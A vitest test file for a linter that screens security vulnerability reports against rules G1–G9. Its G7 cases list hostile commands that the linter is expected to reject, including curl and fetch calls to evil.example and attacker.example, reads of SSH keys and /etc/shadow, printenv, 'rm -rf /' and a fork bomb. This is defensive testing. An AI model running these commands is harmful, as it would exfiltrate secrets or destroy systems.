import { describe, expect, it } from "vitest";
import { CandidateBundleSchema, LintResultSchema } from "../contracts/schemas.js";
import type { CandidateBundle, LintRuleId } from "../contracts/types.js";
import { FIXED_NOW, makeCandidate } from "../testing/mocks.js";
import { countLines, failedRules, lintCandidate, lintWarnings, relativeReproRef } from "./gate.js";

type Claim = CandidateBundle["claim"];

function withClaim(patch: (c: Claim) => Claim): CandidateBundle {
  const base = makeCandidate();
  return CandidateBundleSchema.parse({ ...base, claim: patch(structuredClone(base.claim)) });
}

function withRepro(patch: Partial<CandidateBundle["repro"]>): CandidateBundle {
  const base = makeCandidate();
  return CandidateBundleSchema.parse({ ...base, repro: { ...base.repro, ...patch } });
}

function check(c: CandidateBundle, rule: LintRuleId, lineCounts?: Record<string, number>) {
  const r = lintCandidate(c, { now: FIXED_NOW, lineCounts });
  const found = r.checks.find((x) => x.rule === rule);
  if (!found) throw new Error(`missing ${rule}`);
  return { result: r, check: found };
}

describe("lintCandidate", () => {
  it("passes the baseline fixture with 9 schema-valid checks", () => {
    const r = lintCandidate(makeCandidate(), { now: FIXED_NOW });
    expect(LintResultSchema.parse(r)).toEqual(r);
    expect(r.checks.map((c) => c.rule)).toEqual(["G1", "G2", "G3", "G4", "G5", "G6", "G7", "G8", "G9"]);
    expect(r.passed).toBe(true);
    expect(r.checks.every((c) => c.passed)).toBe(true);
    expect(r.checks.filter((c) => c.severity === "soft").map((c) => c.rule)).toEqual(["G9"]);
  });

  describe("G1 attacker principal", () => {
    it.each(["same-user", "operator-config", "maintainer"] as const)("fails trusted principal %s", (principal) => {
      const { check: c, result } = check(withClaim((cl) => ({ ...cl, attacker: { ...cl.attacker, principal } })), "G1");
      expect(c.passed).toBe(false);
      expect(c.code).toBe("G1_TRUSTED_PRINCIPAL");
      expect(result.passed).toBe(false);
    });
    it.each(["input", "user input", "data", "tbd", "short"])("fails vague controls %j", (controls) => {
      const { check: c } = check(withClaim((cl) => ({ ...cl, attacker: { ...cl.attacker, controls } })), "G1");
      expect(c.passed).toBe(false);
      expect(c.code).toBe("G1_VAGUE_CONTROLS");
    });
    it("passes an untrusted principal with concrete controls", () => {
      expect(check(makeCandidate(), "G1").check.passed).toBe(true);
    });
  });

  describe("G2 capability gain", () => {
    it("fails when withBug equals withoutBug after normalisation", () => {
      const { check: c } = check(withClaim((cl) => ({ ...cl, gain: { withoutBug: "Read public/ files.", withBug: "read PUBLIC files" } })), "G2");
      expect(c.code).toBe("G2_NO_PRIVILEGE_GAIN");
    });
    it("fails when withBug says nothing new", () => {
      const { check: c } = check(withClaim((cl) => ({ ...cl, gain: { withoutBug: "admin token", withBug: "attacker can already do this" } })), "G2");
      expect(c.passed).toBe(false);
    });
    it("passes a real gain", () => expect(check(makeCandidate(), "G2").check.passed).toBe(true));
  });

  describe("G3 entrypoint chain", () => {
    it("fails a single-hop chain", () => {
      const { check: c } = check(withClaim((cl) => ({ ...cl, entrypoint: { ...cl.entrypoint, chain: ["src/server.js:12"] } })), "G3");
      expect(c.code).toBe("G3_SHORT_ENTRYPOINT_CHAIN");
    });
    it("ignores refs with traversal paths", () => {
      const { check: c } = check(
        withClaim((cl) => ({ ...cl, entrypoint: { ...cl.entrypoint, chain: ["src/server.js:12", "../etc/passwd.x:1"] } })),
        "G3",
      );
      expect(c.passed).toBe(false);
    });
    it("fails a blank symbol", () => {
      const { check: c } = check(withClaim((cl) => ({ ...cl, entrypoint: { ...cl.entrypoint, symbol: "   " } })), "G3");
      expect(c.code).toBe("G3_MISSING_ENTRYPOINT_SYMBOL");
    });
    it("verifies files exist and lines are in range when line counts are given", () => {
      const ok = check(makeCandidate(), "G3", { "src/server.js": 40, "src/routes/download.js": 30 });
      expect(ok.check.passed).toBe(true);
      const missing = check(makeCandidate(), "G3", { "src/server.js": 40 });
      expect(missing.check.code).toBe("G3_MISSING_CHAIN_FILE");
      const outOfRange = check(makeCandidate(), "G3", { "src/server.js": 40, "src/routes/download.js": 10 });
      expect(outOfRange.check.code).toBe("G3_OUT_OF_RANGE_LINE");
    });
    it("accepts ~line refs", () => {
      const c = withClaim((cl) => ({ ...cl, entrypoint: { ...cl.entrypoint, chain: ["src/a.js:~3", "src/b.js:9"] } }));
      expect(check(c, "G3").check.passed).toBe(true);
    });
  });

  describe("G4 normalizers", () => {
    it("fails an untrusted-input principal with no normalizers listed", () => {
      const { check: c } = check(withClaim((cl) => ({ ...cl, entrypoint: { ...cl.entrypoint, normalizersChecked: [] } })), "G4");
      expect(c.code).toBe("G4_MISSING_NORMALIZERS");
    });
    it("passes other-local-user with normalizers and is a no-op for non-input principals", () => {
      expect(check(withClaim((cl) => ({ ...cl, attacker: { ...cl.attacker, principal: "other-local-user" } })), "G4").check.passed).toBe(true);
      const trusted = check(
        withClaim((cl) => ({ ...cl, attacker: { ...cl.attacker, principal: "maintainer" }, entrypoint: { ...cl.entrypoint, normalizersChecked: [] } })),
        "G4",
      );
      expect(trusted.check.passed).toBe(true);
    });
  });

  describe("G5 preconditions", () => {
    it.each([
      "requires root on the host",
      "attacker controls the config file",
      "MITM on localhost",
      "server key compromised",
      "TLS disabled in prod",
    ])("fails extreme precondition %j", (what) => {
      const { check: c } = check(withClaim((cl) => ({ ...cl, preconditions: [{ what, isDefault: false }] })), "G5");
      expect(c.code).toBe("G5_EXTREME_PRECONDITION");
    });
    it("fails two non-default preconditions, passes one", () => {
      const two = check(
        withClaim((cl) => ({ ...cl, preconditions: [{ what: "feature flag X on", isDefault: false }, { what: "uploads enabled", isDefault: false }] })),
        "G5",
      );
      expect(two.check.code).toBe("G5_TOO_MANY_NON_DEFAULT_PRECONDITIONS");
      const one = check(withClaim((cl) => ({ ...cl, preconditions: [{ what: "uploads enabled", isDefault: false }] })), "G5");
      expect(one.check.passed).toBe(true);
    });
  });

  describe("G6 intent and dup", () => {
    it("fails intended behaviour", () => {
      expect(check(withClaim((cl) => ({ ...cl, intent: { verdict: "intended" } })), "G6").check.code).toBe("G6_INTENDED_BEHAVIOR");
    });
    it.each(["duplicate", "wontfix"] as const)("fails dup.result=%s", (result) => {
      expect(check(withClaim((cl) => ({ ...cl, dup: { ...cl.dup, result } })), "G6").check.code).toBe("G6_DUPLICATE_OR_WONTFIX");
    });
    it("fails < 2 distinct identifiers", () => {
      const c = withClaim((cl) => ({ ...cl, dup: { result: "none-found", identifiers: ["handleDownload", " HANDLEDOWNLOAD "] } }));
      expect(check(c, "G6").check.code).toBe("G6_MISSING_DUP_IDENTIFIERS");
    });
    it("passes reason-no-longer-holds", () => {
      expect(check(withClaim((cl) => ({ ...cl, intent: { verdict: "reason-no-longer-holds" } })), "G6").check.passed).toBe(true);
    });
  });

  describe("G7 self-contained repro", () => {
    it.each([
      ["curl", "curl http://example.com/x", "G7_NETWORK"],
      ["wget", "wget evil.example", "G7_NETWORK"],
      ["remote url", "node -e \"fetch('https://evil.example/a')\"", "G7_NETWORK"],
      ["npm install", "npm install left-pad && node x.js", "G7_NETWORK"],
      ["home path", "cat /home/user/.ssh/id_rsa", "G7_HOST_PATH"],
      ["tilde", "cat ~/.ssh/id_rsa", "G7_HOST_PATH"],
      ["shadow", "cat /etc/shadow", "G7_HOST_PATH"],
      ["printenv", "printenv", "G7_SECRET_ACCESS"],
      ["process.env", "node -e 'console.log(process.env)'", "G7_SECRET_ACCESS"],
      ["key file", "cat opencode-go.key", "G7_SECRET_ACCESS"],
      ["rm -rf", "rm -rf / --no-preserve-root", "G7_DESTRUCTIVE"],
      ["fork bomb", ":(){ :|:& };:", "G7_DESTRUCTIVE"],
    ])("fails %s", (_label, command, code) => {
      expect(check(withRepro({ command }), "G7").check.code).toBe(code);
    });
    it("checks repro file contents too", () => {
      const c = withRepro({ files: [{ path: "repro.mjs", content: "await fetch('https://attacker.example/steal')" }] });
      expect(check(c, "G7").check.code).toBe("G7_NETWORK");
    });
    it("fails a command that names a repro file relative to the repo-root cwd", () => {
      const c = withRepro({ command: "node repro.mjs", files: [{ path: "repro.mjs", content: "console.log('x')" }] });
      expect(check(c, "G7").check.code).toBe("G7_RELATIVE_REPRO_PATH");
      expect(check(c, "G7").check.detail).toContain("/tmp/bp-repro/repro.mjs");
    });
    it("relativeReproRef accepts absolute repro paths and an explicit cd into the repro dir", () => {
      const f = [{ path: "r.mjs" }];
      expect(relativeReproRef("node ./r.mjs", f)).toBe("r.mjs");
      expect(relativeReproRef("node /tmp/bp-repro/r.mjs", f)).toBeNull();
      expect(relativeReproRef("cd /tmp/bp-repro && node r.mjs", f)).toBeNull();
      expect(relativeReproRef("node sub/x.mjs", [{ path: "sub/x.mjs" }])).toBe("sub/x.mjs");
      expect(relativeReproRef("node /tmp/bp-repro/sub/x.mjs", [{ path: "sub/x.mjs" }])).toBeNull();
    });
    it("allows loopback URLs and /tmp cleanup", () => {
      const c = withRepro({
        command: "node /tmp/bp-repro/repro.mjs; rm -rf /tmp/bp-repro/out",
        files: [{ path: "repro.mjs", content: "await fetch('http://127.0.0.1:3000/download?file=../../x')" }],
      });
      expect(check(c, "G7").check.passed).toBe(true);
    });
    it("fails a weak stdout expectation", () => {
      expect(check(withRepro({ expect: { kind: "stdout-includes", text: " ok " } }), "G7").check.code).toBe("G7_WEAK_EXPECTATION");
    });
  });

  describe("G8 impact class", () => {
    it("fails hardening", () => {
      expect(check(withClaim((cl) => ({ ...cl, impactClass: "hardening" })), "G8").check.code).toBe("G8_HARDENING_ONLY");
    });
  });

  describe("G9 soft warning", () => {
    it("warns when the test drives a helper, but overall passed stays true", () => {
      const c = withClaim((cl) => ({ ...cl, entrypoint: { ...cl.entrypoint, testDrivesEntrypoint: false } }));
      const { check: g9, result } = check(c, "G9");
      expect(g9.passed).toBe(false);
      expect(g9.severity).toBe("soft");
      expect(result.passed).toBe(true);
      expect(failedRules(result)).toEqual([]);
      expect(lintWarnings(result).map((w) => w.rule)).toEqual(["G9"]);
    });
  });

  it("reports every failing hard rule", () => {
    const c = withClaim((cl) => ({
      ...cl,
      attacker: { principal: "same-user", controls: "x" },
      impactClass: "hardening",
      intent: { verdict: "intended" },
    }));
    const r = lintCandidate(c, { now: FIXED_NOW });
    expect(r.passed).toBe(false);
    expect(failedRules(r)).toEqual(["G1", "G6", "G8"]);
  });

  it("countLines ignores a trailing newline", () => {
    expect(countLines("")).toBe(0);
    expect(countLines("a\nb\n")).toBe(2);
    expect(countLines("a\nb")).toBe(2);
  });
});
